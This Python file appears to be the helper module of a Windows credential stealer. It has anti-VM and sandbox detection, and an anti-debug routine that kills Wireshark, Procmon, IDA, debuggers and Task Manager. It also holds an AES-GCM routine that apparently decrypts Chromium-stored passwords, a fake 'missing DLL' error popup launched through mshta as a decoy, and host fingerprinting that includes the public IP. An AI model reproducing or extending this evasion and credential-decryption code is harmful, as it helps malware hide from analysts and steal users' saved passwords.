import ctypes, subprocess, shutil, os, platform
import wmi        
from Cryptodome.Cipher import AES
from wmi import WMI
from uuid import getnode as get_mac
from requests import get
from threading import Thread
from types import FunctionType


def shadow_copy(src, dst) -> None:
    """
    Copies the src file to the dst path using a shadow copy.

    In order to use this function, you must be running as admin and on Windows.
    Shadow copies are normally used to allow in use files to be copied and backed up.
    """
    try:

        c = wmi.WMI()
        drive_letter_with_colon, rest_of_path = os.path.splitdrive(src)
        rest_of_path = rest_of_path.lstrip(os.sep)

        result, shadow_id = c.Win32_ShadowCopy.Create(
            Context="ClientAccessible", Volume=f"{drive_letter_with_colon}{os.sep}"
        )

        shadow_obj = c.Win32_ShadowCopy(ID=shadow_id)
        shadow_obj = shadow_obj[0]
        try:
            shadow_volume_path = shadow_obj.DeviceObject
            # note that os.path.join(..) does not work properly with shadow_volume_path. It would start with \\?\GLOBALROOT...
            return shutil.copy(shadow_volume_path + os.sep + rest_of_path, dst)
        except Exception as e: print(e)
        finally:
            # Make sure we remove the newly created shadow copy
            shadow_obj.Delete_()
    except:
        return shutil.copy(src, dst)



class AntiVM:
    def __init__(self) -> None: ...
    def check(self):
        vms = []
        vms.append(self.CheckGpu())
        vms.append(self.CheckHostName())
        vms.append(self.CheckDLL())
        vms.append(self.CheckProcess())
        vms.append(self.CheckHypervisor())
        penis = []
        for res in filter(None, vms):
            penis.append(res[1])
        return penis
    def CheckGpu(self) -> bool:
        try:
            command_output = subprocess.check_output(
                'wmic path win32_VideoController get name',
                shell=True)
            decoded_output = command_output.decode(errors='ignore').lower().split("\n")
            for x in ("virtualbox", "vmware"):
                if x in decoded_output:
                    return True, x
            return False
        except:
            return False
    def CheckHostName(self) -> bool:
        try:
            hostNames = ['sandbox','cuckoo', 'vm', 'virtual', 'qemu', 'vbox', 'xen']
            hostname = platform.node().lower()
            for name in hostNames:
                if name in hostname:
                    return True, hostname
            return False
        except:
            return False
    def CheckDLL(self) -> bool:
        try:
            handle = ctypes.windll.LoadLibrary("SbieDll.dll")
        except:
            return False
        else:
            return True, "sandbox"
    def CheckProcess(self) -> bool:
        try:
            banned_processes = [
            b"vmtoolsd.exe",     # VMware
            b"vmwaretray.exe",   # VMware
            b"vmacthlp.exe",     # VMware
            b"vboxtray.exe",     # VirtualBox
            b"vboxservice.exe",  # VirtualBox
            b"vmsrvc.exe",       # VirtualBox
            b"prl_tools.exe",    # Parallels
            b"xenservice.exe",   # Xen
                            ]           
            process = subprocess.check_output("tasklist",shell=True)
            result = process.lower()
            for process in banned_processes:
                if process in result.lower():
                    return True, process
            return False
        except Exception as e: 
            print(e)
            return False
    def CheckHypervisor(self) -> bool:
        try:
            output = subprocess.check_output(
                'wmic computersystem get Manufacturer',
                shell=True
            )
            output2 = subprocess.check_output(
                'wmic path Win32_ComputerSystem get Manufacturer',
                shell=True
            )
            if b'vmware' in output.lower() or b"vmware" in output2.lower():
                return True, "vmware"
            return False
        except:
            return False    



def AntiDebug():
    banned_process = ["Procmon64.exe","Procmon.exe", "HTTP Toolkit.exe", "httpdebuggerui.exe","wireshark.exe", "fiddler.exe", "regedit.exe", "taskmgr.exe", "vboxservice.exe", "df5serv.exe", "processhacker.exe", "vboxtray.exe", "vmtoolsd.exe", "vmwaretray.exe", "ida64.exe", "ollydbg.exe",
                                 "pestudio.exe", "vmwareuser.exe", "vgauthservice.exe", "vmacthlp.exe", "x96dbg.exe", "vmsrvc.exe", "x32dbg.exe", "vmusrvc.exe", "prl_cc.exe", "prl_tools.exe", "xenservice.exe", "qemu-ga.exe", "joeboxcontrol.exe", "ksdumperclient.exe", "ksdumper.exe", "joeboxserver.exe"]
    banned = []
    try:
        process_list = subprocess.check_output(
            'tasklist',
            shell=True
        )
        stdout = process_list.decode(errors="ignore", encoding=ENCODING)
        for proc in banned_process:
            if proc.lower() in stdout.lower():
                process_list = subprocess.check_output(
                f'taskkill /F /IM "{proc}"',
                shell=True)
                banned.append(proc)
    except:
        pass
    return banned



def decrypt(secret, password):
        try:
            initialisation_vector = password[3:15]
            encrypted_password = password[15:-16]
            cipher = AES.new(secret, AES.MODE_GCM, initialisation_vector)
            decrypted_pass = cipher.decrypt(encrypted_password)
            return decrypted_pass
        except Exception as e:
            return b""



def Fakerror() -> None:
    FakeError = ("System Error", "The Program can't start because MSVCP140D.DLL is missing from your computer. Try reinstalling the program to fix this problem", 0)
    try:
        title = FakeError[0].replace("\x22", "\\x22").replace("\x27", "\\x22") # Sets the title of the fake error
        message = FakeError[1].replace("\x22", "\\x22").replace("\x27", "\\x22") # Sets the message of the fake error
        cmd = '''mshta "javascript:var sh=new ActiveXObject('WScript.Shell'); sh.Popup('{}', 0, '{}', {}+16);close()"'''.format(message, title, FakeError[2])
        subprocess.check_output(cmd, shell=True) 
        return True
    except:
        return False


def systemData():
    hwid = WMI().Win32_ComputerSystemProduct()[0].UUID
    mac = ':'.join(("%012X" % get_mac())[i:i+2] for i in range(0, 12, 2))
    ip = get('https://jsonip.com').json()['ip']
    motherboard = subprocess.check_output('wmic BASEBOARD get Manufacturer').decode().split('\r\r\n')[1].split('  \r\r\n\r\r\n')[0]
    cpu = subprocess.check_output('wmic CPU get Name').decode().split('\r\r\n')[1].split('  \r\r\n\r\r\n')[0]
    language, *_ = subprocess.check_output('wmic BIOS get CurrentLanguage').decode().split('\r\r\n')[1].split('  \r\r\n\r\r\n')[0].split('|')
    OS = subprocess.check_output('wmic OS get Caption').decode(ENCODING).split('\r\r\n')[1].split('  \r\r\n\r\r\n')[0]
    return hwid, mac, ip, motherboard, cpu, language, OS
    
class SmartThread(Thread):

    def target_(self, *args):
        self._return = self.target(*args)

    
    def __init__(self, target=FunctionType,
                 args=(), kwargs={}):
        self.target = target
        Thread.__init__(self, target=self.target_, args=args, kwargs=kwargs)
        self._return = None
        

    def join(self, *args):
        Thread.join(self, *args)
        return self._return

thread = SmartThread
__str__ = "Utils class"
ENCODING = subprocess.check_output('wmic BIOS get CurrentLanguage').decode().split('\r\r\n')[1].split('  \r\r\n\r\r\n')[0].split('|')[-1]
USER = os.getlogin()


if __name__ == "__main__":
    print(systemData())